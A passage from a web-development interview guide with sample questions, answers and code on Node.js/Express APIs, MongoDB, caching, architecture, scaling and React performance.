 *     summary: Get all products
 *     parameters:
 *       - in: query
 *         name: category
 *         schema:
 *           type: string
 *         required: false
 *     responses:
 *       200:
 *         description: List of products
 */

// 4. Contract Testing (Pact)
// Each consumer defines what they expect
// Provider verifies it doesn't break any consumer's expectations
// If Team A needs { id, name } and Team B needs { id, name, price }
// Provider must always return all three fields

// 5. Feature flags per consumer
app.get('/api/products', async (req, res) => {
  const clientId = req.headers['x-client-id'];
  const features = await getClientFeatures(clientId);
  
  let response = await getProducts();
  
  if (features.includes('extended-metadata')) {
    response = enrichWithMetadata(response);
  }
  
  res.json(response);
});

// 6. Changelog and communication
// Maintain CHANGELOG.md for API
// Notify teams before ANY change
// Give migration window (minimum 30 days for breaking changes)
```

---

<a id="scenario-15-project-based-questions"></a>
## Scenario 15: Project-Based Questions

<a id="q61-explain-one-api-you-built-from-end-to-end"></a>
### Q61. Explain one API you built from end to end.

> **📖 Definition:** An end-to-end walkthrough covers the request lifecycle: route, validation, auth, controller, service, DB, response, errors, testing and deployment.
>
> **🏢 Real-time Example:** Example: `POST /orders` in an e-commerce app. Validate cart, check stock, create order in a transaction, publish an event, return 201 with the order ID.

**Answer (Example: E-commerce Order API):**

```
Architecture:
Client (React) → Express API → MongoDB → Redis (cache) → S3 (images)

Flow: POST /api/orders

1. Request comes in with: { productId, quantity, shippingAddress }
2. Auth middleware validates JWT token, extracts userId
3. Validation middleware checks required fields
4. Controller:
   a. Checks product exists and has sufficient stock
   b. Calculates total price (product.price × quantity + tax + shipping)
   c. Creates order document in MongoDB (status: 'pending')
   d. Decrements product stock atomically ($inc: { stock: -quantity })
   e. Publishes 'order.created' event to message queue
5. Background workers:
   a. Payment worker: Initiates payment capture
   b. Notification worker: Sends order confirmation email
   c. Inventory worker: Updates warehouse system
6. Response: 201 with order details and estimated delivery
```

```javascript
// Simplified code:
const createOrder = asyncHandler(async (req, res) => {
  const { productId, quantity, shippingAddress } = req.body;
  const userId = req.user.id;
  
  // 1. Validate product and stock
  const product = await Product.findById(productId);
  if (!product) throw new NotFoundError('Product');
  if (product.stock < quantity) throw new ValidationError('Insufficient stock');
  
  // 2. Calculate total
  const subtotal = product.price * quantity;
  const tax = subtotal * 0.18; // 18% GST
  const shipping = subtotal > 500 ? 0 : 50;
  const total = subtotal + tax + shipping;
  
  // 3. Create order with transaction
  const session = await mongoose.startSession();
  session.startTransaction();
  
  try {
    const order = await Order.create([{
      userId, productId, quantity,
      subtotal, tax, shipping, total,
      shippingAddress,
      status: 'pending'
    }], { session });
    
    await Product.updateOne(
      { _id: productId, stock: { $gte: quantity } },
      { $inc: { stock: -quantity } }
    ).session(session);
    
    await session.commitTransaction();
    
    // 4. Async events (non-blocking)
    orderQueue.add('processPayment', { orderId: order[0]._id, total });
    notificationQueue.add('orderConfirmation', { userId, orderId: order[0]._id });
    
    res.status(201).json({ success: true, data: order[0] });
  } catch (error) {
    await session.abortTransaction();
    throw error;
  } finally {
    session.endSession();
  }
});
```

---

<a id="q62-which-part-of-your-project-are-you-most-proud-of-and-why"></a>
### Q62. Which part of your project are you most proud of and why?

> **📖 Definition:** This behavioral question tests ownership. Use the STAR format: Situation, Task, Action, Result with numbers.
>
> **🏢 Real-time Example:** 'I reduced the dashboard API from 8s to 600ms by adding indexes and Redis caching, which cut support complaints by 40%.'

**Answer Framework:**

```
Pick something that shows:
1. Technical depth
2. Problem-solving ability
3. Impact on business/users

Example Answer:
"I'm most proud of the caching layer I implemented for our product catalog API.

PROBLEM: 
- API was getting 30,000+ requests/minute
- Average response time was 2.5 seconds
- Database CPU was at 90%

SOLUTION:
- Implemented 3-layer caching (in-memory → Redis → DB)
- Used cache-aside pattern with intelligent invalidation
- Added cache warming for top 500 products on server start
- Implemented stale-while-revalidate for non-critical data

RESULT:
- Response time dropped from 2.5s to 15ms (99.4% improvement)
- Database load reduced by 85%
- Saved ~$400/month in infrastructure costs
- Zero downtime during Redis failures (graceful degradation)

WHY I'M PROUD:
- Solved a real production problem
- Required understanding of trade-offs (consistency vs speed)
- Measurable business impact
- System remained reliable even when cache was down"
```

---

<a id="q63-tell-us-about-the-most-challenging-production-bug-you-fixed"></a>
### Q63. Tell us about the most challenging production bug you fixed.

> **📖 Definition:** Behavioral question testing debugging process: how you detect, mitigate, find root cause and prevent recurrence.
>
> **🏢 Real-time Example:** 'Orders were duplicated during a sale. Root cause was a retry without idempotency keys. I added a unique idempotency key and a DB unique index.'

**Answer Framework:**

```
Structure: Situation → Investigation → Root Cause → Fix → Prevention

Example:
"Users reported intermittent 'Order not found' errors after placing orders.

INVESTIGATION:
1. Checked logs - orders were being created successfully
2. The GET request for order details sometimes returned 404
3. Noticed it only happened under high load

ROOT CAUSE:
We had 3 application instances behind a load balancer. We were using MongoDB
replica set, and after creating an order on the PRIMARY, the GET request 
sometimes went to read from a SECONDARY that hadn't replicated yet 
(read-after-write inconsistency).

FIX:
1. Immediate: Added 'readPreference: primaryPreferred' for order queries
   right after creation
2. Long-term: Implemented read-your-writes pattern using a session token
   that routes the user to primary for 5 seconds after any write

PREVENTION:
- Added integration tests that simulate replica lag
- Documented our read consistency policy
- Set up alerts for replication lag > 2 seconds"
```

---

<a id="q64-how-did-you-optimize-one-slow-api-in-your-project"></a>
### Q64. How did you optimize one slow API in your project?

> **📖 Definition:** Performance optimization story: measure first, find the bottleneck, apply the fix, and show before/after numbers.
>
> **🏢 Real-time Example:** 'The reports API took 12s. Profiling showed an N+1 query. I replaced it with one aggregation and an index, getting it down to 800ms.'

**Answer Example:**

```javascript
// Before optimization:
// GET /api/dashboard - Response time: 8.5 seconds

app.get('/api/dashboard', async (req, res) => {
  // Problem 1: Sequential queries (could be parallel)
  const user = await User.findById(req.user.id);
  const orders = await Order.find({ userId: req.user.id });
  const products = await Product.find({ sellerId: req.user.id });
  const reviews = await Review.find({ userId: req.user.id });
  
  // Problem 2: N+1 query - loop with DB calls
  for (const order of orders) {
    order.productDetails = await Product.findById(order.productId); // 50 queries!
  }
  
  // Problem 3: No projection - fetching all fields
  // Problem 4: No caching - same data fetched every time
  
  res.json({ user, orders, products, reviews });
});

// After optimization:
// GET /api/dashboard - Response time: 180ms (97% improvement!)

app.get('/api/dashboard', async (req, res) => {
  const cacheKey = `dashboard:${req.user.id}`;
  const cached = await redis.get(cacheKey);
  if (cached) return res.json(JSON.parse(cached));
  
  // Fix 1: Parallel queries
  const [user, orders, products, reviews] = await Promise.all([
    User.findById(req.user.id).select('name email avatar').lean(),
    Order.find({ userId: req.user.id })
      .sort({ createdAt: -1 })
      .limit(10)
      .populate('productId', 'name price image') // Fix 2: populate instead of N+1
      .lean(),
    Product.find({ sellerId: req.user.id }).select('name price stock').lean(),
    Review.find({ userId: req.user.id }).limit(5).lean()
  ]);
  
  const response = { user, orders, products, reviews };
  
  // Fix 3: Cache for 2 minutes
  await redis.setEx(cacheKey, 120, JSON.stringify(response));
  
  res.json(response);
});

// Also added:
// - Compound index: { userId: 1, createdAt: -1 }
// - Connection pooling: maxPoolSize: 50
```

---

<a id="q65-describe-your-applications-architecture"></a>
### Q65. Describe your application's architecture.

> **📖 Definition:** Architecture overview: describe components (frontend, API, DB, cache, queue, storage), how they communicate, and how they scale and are deployed.
>
> **🏢 Real-time Example:** 'React frontend on Vercel, Node/Express API in Docker on AWS behind a load balancer, MongoDB Atlas, Redis for cache, S3 for files, GitHub Actions for CI/CD.'

**Answer Template:**

```
My Application: E-commerce Platform (MERN Stack)

┌─────────────┐     ┌──────────────┐     ┌─────────────┐
│   React.js  │────▶│   Express.js │────▶│   MongoDB   │
│  (Frontend) │     │   (Backend)  │     │  (Database) │
└─────────────┘     └──────────────┘     └─────────────┘
       │                    │                     
       │                    ├────▶ Redis (Cache + Sessions)
       │                    ├────▶ AWS S3 (File Storage)
       │                    ├────▶ Bull Queue (Background Jobs)
       │                    └────▶ Nodemailer (Emails)
       │
       └────▶ CloudFront CDN (Static Assets)

Frontend:
- React.js with Zustand (state management)
- React Router for navigation
- Axios with interceptors for API calls
- Deployed on Vercel/Netlify

Backend:
- Express.js REST API
- JWT authentication (access + refresh tokens)
- Role-based authorization (user, admin, seller)
- Input validation with Joi
- Error handling middleware (centralized)
- Rate limiting and security (Helmet, CORS)

Database:
- MongoDB Atlas (managed cluster)
- Mongoose ODM
- Indexes on frequently queried fields
- Transactions for order processing

Infrastructure:
- Docker containers
- AWS EC2 (or ECS for container orchestration)
- Nginx reverse proxy
- PM2 process manager
- GitHub Actions for CI/CD
- CloudWatch for monitoring
```

---

<a id="q66-q70-quick-answers"></a>
### Q66-Q70 Quick Answers:

> **📖 Definition:** Quick answers to common project questions (authentication, deployment, monitoring, exceptions, redesign). Tie each answer to your own project with a concrete example.
>
> **🏢 Real-time Example:** For authentication: 'We used JWT with refresh tokens in httpOnly cookies and role-based middleware.' Be ready to name tools you actually used.

**Q66. How did you implement authentication?**
- JWT-based with access token (15min) + refresh token (7 days)
- Bcrypt for password hashing (salt rounds: 12)
- HTTP-only cookies for refresh tokens
- Role-based middleware for authorization
- Token blacklist in Redis for logout

**Q67. How did you deploy your application?**
- Dockerized both frontend and backend
- GitHub Actions: lint → test → build → push to ECR → deploy to ECS
- Blue-green deployment with ALB health checks
- Environment variables via AWS Secrets Manager

**Q68. How did you monitor production issues?**
- Structured JSON logs with Winston
- CloudWatch Logs + Alarms (CPU > 80%, Error rate > 5%)
- Sentry for error tracking (stack traces, user context)
- Health check endpoints polled every 30 seconds
- PagerDuty alerts for critical issues

**Q69. How did you handle exceptions and logging?**
- Global error handling middleware (catches all async errors)
- Custom AppError class with statusCode
- Different error responses for dev vs production
- Request ID in every log entry for tracing
- Log levels: error, warn, info, debug

**Q70. If you had to redesign your backend today, what would you improve?**
- Add TypeScript for type safety
- Event-driven architecture (EventEmitter/Message Queue) instead of direct calls
- GraphQL for complex data fetching (eliminate over/under-fetching)
- Better test coverage (unit + integration + e2e)
- API versioning from day one
- Rate limiting per user, not just per IP
- OpenTelemetry for distributed tracing
- Database read replicas for heavy read operations

---

<a id="bonus-additional-high-frequency-interview-questions"></a>
## Bonus: Additional High-Frequency Interview Questions

<a id="q71-what-is-the-event-loop-in-nodejs-explain-with-example"></a>
### Q71. What is the Event Loop in Node.js? Explain with example.

> **📖 Definition:** The event loop is the mechanism that lets single-threaded Node.js handle many concurrent operations by offloading I/O and processing callbacks when ready.
>
> **🏢 Real-time Example:** A restaurant with one waiter: he takes an order, passes it to the kitchen (I/O), and serves other tables instead of waiting. When the food is ready (callback), he delivers it.

**Answer:**

```javascript
// Node.js is single-threaded but handles concurrency via the Event Loop

// Event Loop Phases:
// 1. Timers (setTimeout, setInterval)
// 2. Pending Callbacks (I/O callbacks)
// 3. Idle/Prepare (internal)
// 4. Poll (I/O events - file read, network)
// 5. Check (setImmediate)
// 6. Close (socket.on('close'))

console.log('1. Start');                           // Sync - runs first

setTimeout(() => console.log('2. Timeout'), 0);    // Timer phase

setImmediate(() => console.log('3. Immediate'));    // Check phase

Promise.resolve().then(() => console.log('4. Promise')); // Microtask (before next phase)

process.nextTick(() => console.log('5. NextTick')); // Microtask (highest priority)

console.log('6. End');                             // Sync - runs second

// Output:
// 1. Start
// 6. End
// 5. NextTick (microtask - highest priority)
// 4. Promise (microtask)
// 2. Timeout (or 3. Immediate - order varies)
// 3. Immediate (or 2. Timeout)

// Why it matters for interviews:
// - Explains how Node handles 10,000+ connections on single thread
// - Blocking the event loop (CPU-heavy code) blocks ALL users
// - I/O operations are non-blocking (delegated to OS/libuv thread pool)
```

---

<a id="q72-difference-between-sql-and-nosql-when-to-use-which"></a>
### Q72. Difference between SQL and NoSQL. When to use which?

> **📖 Definition:** SQL databases are relational with fixed schemas and joins. NoSQL (like MongoDB) stores flexible documents and scales horizontally easily.
>
> **🏢 Real-time Example:** Banking transactions need ACID and relations, so SQL. A product catalog with varying attributes (phones vs shirts) suits MongoDB.

**Answer:**

| Feature | SQL (PostgreSQL/MySQL) | NoSQL (MongoDB) |
|---------|----------------------|-----------------|
| Schema | Fixed, structured | Flexible, dynamic |
| Relationships | JOINs, foreign keys | Embedded docs, references |
| Scaling | Vertical (bigger server) | Horizontal (more servers) |
| Transactions | Strong ACID | Limited (multi-doc since v4) |
| Query Language | SQL | JSON-based queries |
| Best for | Complex relationships | Rapid development, varied data |

```
USE SQL WHEN:
- Complex relationships (e-commerce with orders, products, users, reviews)
- Need ACID transactions (banking, payments)
- Data structure won't change much
- Need complex JOINs and aggregations

USE NoSQL WHEN:
- Flexible/evolving schema (startup MVP)
- High read/write throughput
- Hierarchical data (comments, catalogs)
- Horizontal scaling needed
- Real-time apps (chat, IoT, gaming)

REAL EXAMPLE:
An e-commerce app might use BOTH:
- PostgreSQL: Users, Orders, Payments (relational, transactional)
- MongoDB: Product catalogs (varied attributes per category)
- Redis: Sessions, caching, real-time inventory counts
```

---

<a id="q73-what-are-design-patterns-youve-used-in-nodejs"></a>
### Q73. What are Design Patterns you've used in Node.js?

> **📖 Definition:** Design patterns are reusable solutions to common problems, e.g. Singleton, Factory, Middleware, Observer, Repository.
>
> **🏢 Real-time Example:** A single shared DB connection is a Singleton. Express middleware is a Chain of Responsibility. `EventEmitter` is Observer.

**Answer:**

```javascript
// 1. Singleton Pattern (Database connection)
class Database {
  static instance = null;
  
  static getInstance() {
    if (!Database.instance) {
      Database.instance = mongoose.connect(MONGO_URI);
    }
    return Database.instance;
  }
}

// 2. Factory Pattern (Creating different notification types)
class NotificationFactory {
  static create(type, data) {
    switch (type) {
      case 'email': return new EmailNotification(data);
      case 'sms': return new SMSNotification(data);
      case 'push': return new PushNotification(data);
      default: throw new Error(`Unknown notification type: ${type}`);
    }
  }
}

// 3. Observer Pattern (EventEmitter)
const EventEmitter = require('events');
const orderEvents = new EventEmitter();

// Register observers
orderEvents.on('orderCreated', (order) => sendConfirmationEmail(order));
orderEvents.on('orderCreated', (order) => updateInventory(order));
orderEvents.on('orderCreated', (order) => notifyWarehouse(order));

// Emit event
async function createOrder(data) {
  const order = await Order.create(data);
  orderEvents.emit('orderCreated', order); // All observers notified
  return order;
}

// 4. Middleware Pattern (Express)
// Chain of responsibility - each middleware decides to pass or reject
app.use(logger);
app.use(authenticate);
app.use(authorize);
app.use(validate);
// Each calls next() to pass to next in chain

// 5. Repository Pattern (Data access abstraction)
class ProductRepository {
  async findById(id) { return Product.findById(id).lean(); }
  async findByCategory(cat) { return Product.find({ category: cat }).lean(); }
  async create(data) { return Product.create(data); }
  async update(id, data) { return Product.findByIdAndUpdate(id, data, { new: true }); }
  async delete(id) { return Product.findByIdAndDelete(id); }
}
```

---

<a id="q74-how-does-garbage-collection-work-in-nodejs"></a>
### Q74. How does Garbage Collection work in Node.js?

> **📖 Definition:** Garbage collection (V8) automatically frees memory of objects that are no longer reachable, using generational collection (young and old space).
>
> **🏢 Real-time Example:** Like a cleaner removing items from a room that nobody uses anymore. If you keep a reference in a global array, the cleaner cannot remove it (leak).

**Answer:**

```javascript
// V8 Engine uses Generational Garbage Collection:

// 1. Young Generation (Scavenger)
// - New objects allocated here (small space ~1-8MB)
// - Collected frequently (fast)
// - Objects that survive 2 GC cycles move to Old Generation

// 2. Old Generation (Mark-Sweep-Compact)
// - Long-lived objects
// - Collected less frequently (slower, causes pauses)
// - Triggered when heap grows significantly

// Monitor GC:
// node --trace-gc server.js

// Manual GC (only for debugging):
// node --expose-gc server.js
// global.gc();

// Impact on performance:
// - GC pauses can cause latency spikes (10-100ms)
// - Large heaps = longer GC pauses
// - Reduce allocations = fewer GC cycles

// Best practices:
// 1. Reuse objects instead of creating new ones
// BAD: 
app.get('/api/data', (req, res) => {
  const config = { timeout: 5000, retries: 3 }; // New object every request!
  // ...
});

// GOOD:
const config = { timeout: 5000, retries: 3 }; // Created once
app.get('/api/data', (req, res) => {
  // Use existing config
});

// 2. Use streams for large data (don't load all into memory)
// 3. Set references to null when done with large objects
// 4. Use WeakMap/WeakSet for caches that should be GC'd
```

---

<a id="q75-explain-rest-api-best-practices"></a>
### Q75. Explain REST API best practices.

> **📖 Definition:** REST best practices: resource-based URLs, correct HTTP verbs and status codes, versioning, pagination, filtering, consistent errors, auth and idempotency.
>
> **🏢 Real-time Example:** `GET /api/v1/users?page=2`, `POST /api/v1/users` returns 201, `DELETE /api/v1/users/5` returns 204.

**Answer:**

```javascript
// 1. Use proper HTTP methods
GET    /api/products        // List all
GET    /api/products/:id    // Get one
POST   /api/products        // Create
PUT    /api/products/:id    // Full update
PATCH  /api/products/:id    // Partial update
DELETE /api/products/:id    // Delete

// 2. Use proper status codes
200 - OK (GET, PUT success)
201 - Created (POST success)
204 - No Content (DELETE success)
400 - Bad Request (validation error)
401 - Unauthorized (not logged in)
403 - Forbidden (no permission)
404 - Not Found
409 - Conflict (duplicate)
422 - Unprocessable Entity
429 - Too Many Requests
500 - Internal Server Error

// 3. Consistent response format
// Success:
{
  "success": true,
  "data": { /* actual data */ },
  "meta": { "page": 1, "total": 100, "limit": 20 }
}

// Error:
{
  "success": false,
  "message": "Product not found",
  "errorCode": "PRODUCT_NOT_FOUND"
}

// 4. Filtering, Sorting, Pagination
GET /api/products?category=electronics&sort=-price&page=2&limit=20

// 5. Use plural nouns (products, not product)
// 6. Nest resources logically
GET /api/users/:userId/orders       // Orders for a specific user
GET /api/products/:productId/reviews // Reviews for a product

// 7. Versioning
/api/v1/products
/api/v2/products

// 8. HATEOAS (Hypermedia links)
{
  "data": { "id": 1, "name": "iPhone" },
  "links": {
    "self": "/api/products/1",
    "reviews": "/api/products/1/reviews",
    "seller": "/api/users/42"
  }
}
```

---

<a id="q76-what-is-the-difference-between-monolithic-and-microservices-architecture"></a>
### Q76. What is the difference between Monolithic and Microservices architecture?

> **📖 Definition:** A monolith is one deployable unit. Microservices split the app into small independent services that communicate over the network.
>
> **🏢 Real-time Example:** A startup begins with a monolith for speed. As Netflix-like scale grows, they split Payments, Users and Catalog into separate services so teams deploy independently.

**Answer:**

```
MONOLITHIC:
┌─────────────────────────────────┐
│         Single Application       │
│  ┌───────┐ ┌───────┐ ┌───────┐ │
│  │ Users │ │Orders │ │Payment│ │
│  └───────┘ └───────┘ └───────┘ │
│        Single Database           │
└─────────────────────────────────┘

Pros: Simple to develop, deploy, debug
Cons: Hard to scale, single point of failure, long deploy cycles

MICROSERVICES:
┌──────────┐  ┌──────────┐  ┌──────────┐
│User Svc  │  │Order Svc │  │Payment Svc│
│  +DB     │  │  +DB     │  │  +DB      │
└──────────┘  └──────────┘  └──────────┘
     │              │              │
     └──────── Message Queue ──────┘

Pros: Independent scaling, tech flexibility, resilience
Cons: Complex, distributed debugging, eventual consistency

WHEN TO USE WHAT:
- Startup/Small team → Monolith (simple, fast development)
- Growing team (10+ devs) → Consider microservices
- High scale needed for specific feature → Extract that service

MY APPROACH:
"Start monolith, extract microservices when needed"
- Begin with well-structured monolith (modular code)
- When a module needs independent scaling, extract it
- Don't start with microservices unless team is experienced
```

---

<a id="q77-how-do-you-handle-database-migrations-in-production"></a>
### Q77. How do you handle database migrations in production?

> **📖 Definition:** Production migrations must be backward compatible, tested, reversible and run without long locks, often in expand/contract steps.
>
> **🏢 Real-time Example:** Renaming a column: first add the new column and write to both, backfill data, switch reads, then drop the old column in a later release.

**Answer:**

```javascript
// MongoDB doesn't enforce schema, but you still need migrations for:
// - Adding default values to existing documents
// - Renaming fields
// - Restructuring data
// - Adding indexes

// Using migrate-mongo:
// npm install -g migrate-mongo
// migrate-mongo init
// migrate-mongo create add-user-role

// migrations/20240315-add-user-role.js
module.exports = {
  async up(db) {
    // Add 'role' field to all users who don't have it
    await db.collection('users').updateMany(
      { role: { $exists: false } },
      { $set: { role: 'user' } }
    );
    
    // Create index
    await db.collection('users').createIndex({ role: 1 });
    
    console.log('Migration: Added role field to users');
  },
  
  async down(db) {
    // Rollback
    await db.collection('users').updateMany({}, { $unset: { role: '' } });
    await db.collection('users').dropIndex({ role: 1 });
  }
};

// Run: migrate-mongo up
// Rollback: migrate-mongo down

// Best Practices:
// 1. Always write both up() and down()
// 2. Test migrations on staging first
// 3. For large collections, batch updates:
async function batchMigrate(db) {
  const batchSize = 1000;
  let processed = 0;
  
  while (true) {
    const result = await db.collection('users').updateMany(
      { role: { $exists: false } },
      { $set: { role: 'user' } },
      { limit: batchSize }
    );
    
    processed += result.modifiedCount;
    console.log(`Processed: ${processed}`);
    
    if (result.modifiedCount < batchSize) break;
    await new Promise(r => setTimeout(r, 1000)); // Don't overwhelm DB
  }
}

// 4. Non-breaking migration strategy:
// Step 1: Add new field (backward compatible)
// Step 2: Deploy code that writes to both old and new fields
// Step 3: Backfill old documents
// Step 4: Deploy code that only uses new field
// Step 5: Remove old field (optional)
```

---

<a id="q78-explain-websocket-vs-rest-when-to-use-which"></a>
### Q78. Explain WebSocket vs REST. When to use which?

> **📖 Definition:** REST is request/response over HTTP. WebSocket is a persistent two-way connection for real-time updates.
>
> **🏢 Real-time Example:** Use REST for loading a product list. Use WebSocket for live chat, stock tickers or Uber driver location tracking.

**Answer:**

```javascript
// REST: Request-Response (Client asks, server answers)
// WebSocket: Bidirectional persistent connection (both can send anytime)

// REST (HTTP):
// Client ──request──▶ Server
// Client ◀──response── Server
// Connection closes after each request

// WebSocket:
// Client ◀──────────▶ Server
// Persistent connection, real-time data flow

// USE REST FOR:
// - CRUD operations (create user, get products)
// - Stateless operations
// - Cacheable data
// - Simple request-response patterns

// USE WEBSOCKET FOR:
// - Real-time chat
// - Live notifications
// - Stock price ticker
// - Online gaming
// - Collaborative editing (Google Docs)
// - Live sports scores

// WebSocket example with Socket.io:
const { Server } = require('socket.io');
const io = new Server(httpServer, { cors: { origin: '*' } });

io.on('connection', (socket) => {
  console.log('User connected:', socket.id);
  
  // Join a chat room
  socket.on('joinRoom', (room) => {
    socket.join(room);
    socket.to(room).emit('userJoined', { userId: socket.userId });
  });
  
  // Real-time message
  socket.on('sendMessage', (data) => {
    io.to(data.room).emit('newMessage', {
      userId: socket.userId,
      message: data.message,
      timestamp: new Date()
    });
  });
  
  // Typing indicator
  socket.on('typing', (room) => {
    socket.to(room).emit('userTyping', { userId: socket.userId });
  });
  
  socket.on('disconnect', () => {
    console.log('User disconnected:', socket.id);
  });
});
```

---

<a id="q79-how-do-you-handle-environment-specific-configurations"></a>
### Q79. How do you handle environment-specific configurations?

> **📖 Definition:** Environment config keeps settings (DB URLs, keys) outside code, using env variables per environment (dev/staging/prod) and secret managers.
>
> **🏢 Real-time Example:** Dev uses a local Mongo URL, production reads `MONGO_URI` from AWS Secrets Manager. The same code runs in both.

**Answer:**

```javascript
// 1. Environment variables (.env files)
// .env.development
NODE_ENV=development
PORT=5000
MONGO_URI=mongodb://localhost:27017/myapp_dev
JWT_SECRET=dev-secret-key
REDIS_URL=redis://localhost:6379

// .env.production
NODE_ENV=production
PORT=5000
MONGO_URI=mongodb+srv://user:pass@cluster.mongodb.net/myapp_prod
JWT_SECRET=super-secret-production-key-from-secrets-manager
REDIS_URL=redis://prod-redis.aws.com:6379

// 2. Config module
// config/index.js
const config = {
  development: {
    db: { uri: process.env.MONGO_URI, poolSize: 5 },
    jwt: { secret: process.env.JWT_SECRET, expiresIn: '24h' },
    cors: { origin: 'http://localhost:3000' },
    rateLimit: { max: 1000 }, // Relaxed for dev
    logging: { level: 'debug' }
  },
  production: {
    db: { uri: process.env.MONGO_URI, poolSize: 50 },
    jwt: { secret: process.env.JWT_SECRET, expiresIn: '15m' },
    cors: { origin: 'https://myapp.com' },
    rateLimit: { max: 100 },
    logging: { level: 'error' }
  },
  test: {
    db: { uri: 'mongodb://localhost:27017/myapp_test', poolSize: 5 },
    jwt: { secret: 'test-secret', expiresIn: '1h' },
    cors: { origin: '*' },
    rateLimit: { max: 10000 },
    logging: { level: 'silent' }
  }
};

module.exports = config[process.env.NODE_ENV || 'development'];

// 3. NEVER commit secrets to git
// .gitignore should include: .env, .env.local, .env.production
// Use AWS Secrets Manager, Vault, or CI/CD secrets for production
```

---

<a id="q80-what-is-horizontal-vs-vertical-scaling"></a>
### Q80. What is Horizontal vs Vertical Scaling?

> **📖 Definition:** Vertical scaling adds more power (CPU/RAM) to one machine. Horizontal scaling adds more machines behind a load balancer.
>
> **🏢 Real-time Example:** On sale day, upgrading one server to a bigger one is vertical. Running 10 identical servers behind a load balancer is horizontal and has no single point of failure.

**Answer:**

```
VERTICAL SCALING (Scale Up):
- Add more power to existing server
- 2GB RAM → 16GB RAM
- 2 CPU → 16 CPU
- Simpler but has limits
- Single point of failure

HORIZONTAL SCALING (Scale Out):
- Add more servers
- 1 server → 10 servers behind load balancer
- Virtually unlimited scaling
- Requires stateless application design

For Node.js apps:
┌──────────────────────────────────────┐
│           Load Balancer (Nginx/ALB)   │
└──────────┬────────────┬──────────────┘
           │            │            │
     ┌─────▼───┐  ┌─────▼───┐  ┌─────▼───┐
     │ Node #1 │  │ Node #2 │  │ Node #3 │
     └─────────┘  └─────────┘  └─────────┘
           │            │            │
     ┌─────▼────────────▼────────────▼─────┐
     │        Shared State (Redis)          │
     └─────────────────────────────────────┘
     
Requirements for horizontal scaling:
1. Stateless servers (no in-memory sessions)
2. Shared session store (Redis)
3. Shared file storage (S3, not local disk)
4. Database that can handle multiple connections
5. Centralized logging
```

---

<a id="bonus-react-frontend-interview-questions"></a>
## Bonus: React/Frontend Interview Questions

<a id="q81-what-is-virtual-dom-and-how-does-it-work"></a>
### Q81. What is Virtual DOM and how does it work?

> **📖 Definition:** The Virtual DOM is a lightweight JS copy of the real DOM. React compares old and new versions (diffing) and updates only the changed parts.
>
> **🏢 Real-time Example:** In a todo list, adding one item updates just one `<li>` in the real DOM rather than re-rendering the whole list.

**Answer:**

```javascript
// Virtual DOM = JavaScript representation of real DOM
// React doesn't update real DOM directly — it's too expensive

// Flow:
// 1. State changes → New Virtual DOM created
// 2. Diff (reconciliation) between old and new Virtual DOM
// 3. Only changed elements updated in real DOM (minimal updates)

// Example:
function Counter() {
  const [count, setCount] = useState(0);
  
  return (
    <div>
      <h1>Count: {count}</h1>        {/* Only this text updates */}
      <p>This paragraph stays same</p> {/* Not re-rendered in real DOM */}
      <button onClick={() => setCount(count + 1)}>Increment</button>
    </div>
  );
}

// When count changes:
// Virtual DOM diff finds: only <h1> text node changed
// Real DOM update: changes only that text node
// Rest of DOM untouched = FAST!
```

---

<a id="q82-useeffect-vs-uselayouteffect"></a>
### Q82. useEffect vs useLayoutEffect?

> **📖 Definition:** `useEffect` runs after the browser paints. `useLayoutEffect` runs synchronously after DOM updates but before paint, used for measuring layout.
>
> **🏢 Real-time Example:** Use `useEffect` for fetching data. Use `useLayoutEffect` to measure a tooltip's size and position it before the user sees it, avoiding flicker.

**Answer:**

```javascript
// useEffect: Runs AFTER paint (async, non-blocking)
// useLayoutEffect: Runs BEFORE paint (sync, blocks render)

useEffect(() => {
  // Runs after browser paints the screen
  // Good for: API calls, subscriptions, logging
  fetchData();
}, []);

useLayoutEffect(() => {
  // Runs before browser paints
  // Good for: DOM measurements, scroll position, animations
  const height = elementRef.current.getBoundingClientRect().height;
  // Avoids visual "flicker"
}, []);

// Rule: Use useEffect by default
// Use useLayoutEffect only when you need to measure/modify DOM before user sees it
```

---

<a id="q83-how-do-you-optimize-react-performance"></a>
### Q83. How do you optimize React performance?

> **📖 Definition:** React optimization reduces unnecessary re-renders and bundle size using `React.memo`, `useMemo`, `useCallback`, code splitting, lazy loading and list virtualization.
>
> **🏢 Real-time Example:** A table with 10,000 rows lags. Using `react-window` renders only visible rows, and `React.memo` stops row re-rendering on unrelated state changes.

**Answer:**

```javascript
// 1. React.memo (prevent unnecessary re-renders)
const ProductCard = React.memo(({ product }) => {
  return <div>{product.name} - ₹{product.price}</div>;
});
// Only re-renders if product prop actually changes

// 2. useMemo (expensive calculations)
const filteredProducts = useMemo(() => {
  return products.filter(p => p.category === selectedCategory);
}, [products, selectedCategory]); // Recompute only when these change

// 3. useCallback (stable function references)
const handleClick = useCallback((id) => {
  setSelected(id);
}, []); // Same function reference across renders

// 4. Lazy loading (code splitting)
const Dashboard = React.lazy(() => import('./pages/Dashboard'));

function App() {
  return (
    <Suspense fallback={<Loading />}>
      <Dashboard />
    </Suspense>
  );
}

// 5. Virtualization (for long lists)
import { FixedSizeList } from 'react-window';

function ProductList({ products }) {
  return (
    <FixedSizeList height={600} itemCount={products.length} itemSize={80}>
      {({ index, style }) => (
        <div style={style}>{products[index].name}</div>
      )}
    </FixedSizeList>
  );
}
// Renders only visible items (not all 10,000!)

// 6. Avoid inline objects/functions in JSX
// BAD: Creates new object every render
<Component style={{ color: 'red' }} onClick={() => handle(id)} />

// GOOD: Stable references
const style = useMemo(() => ({ color: 'red' }), []);
const handleClick = useCallback(() => handle(id), [id]);
<Component style={style} onClick={handleClick} />
```

---

<a id="q84-what-is-state-management-when-to-use-context-vs-redux-vs-zustand"></a>
### Q84. What is state management? When to use Context vs Redux vs Zustand?

> **📖 Definition:** State management is how an app stores and shares data across components. Context suits simple/global values, Redux suits large complex apps, Zustand is a lightweight store.
>
> **🏢 Real-time Example:** Theme or logged-in user: Context. Large enterprise dashboard with many interacting slices and devtools: Redux. A small app's cart: Zustand.

**Answer:**

```javascript
// Context API: Simple, built-in, for low-frequency updates
// Good for: Theme, Auth, Language
// Bad for: Frequently changing data (causes full re-render tree)

const AuthContext = createContext();
function AuthProvider({ children }) {
  const [user, setUser] = useState(null);
  return (
    <AuthContext.Provider value={{ user, setUser }}>
      {children}
    </AuthContext.Provider>
  );
}

// Redux: Complex state, middleware, time-travel debugging
// Good for: Large apps with complex state interactions
// Overkill for: Small to medium apps

// Zustand: Simple, minimal boilerplate, great for medium apps
// Best of both worlds - simple like Context, performant like Redux
import { create } from 'zustand';

const useStore = create((set) => ({
  products: [],
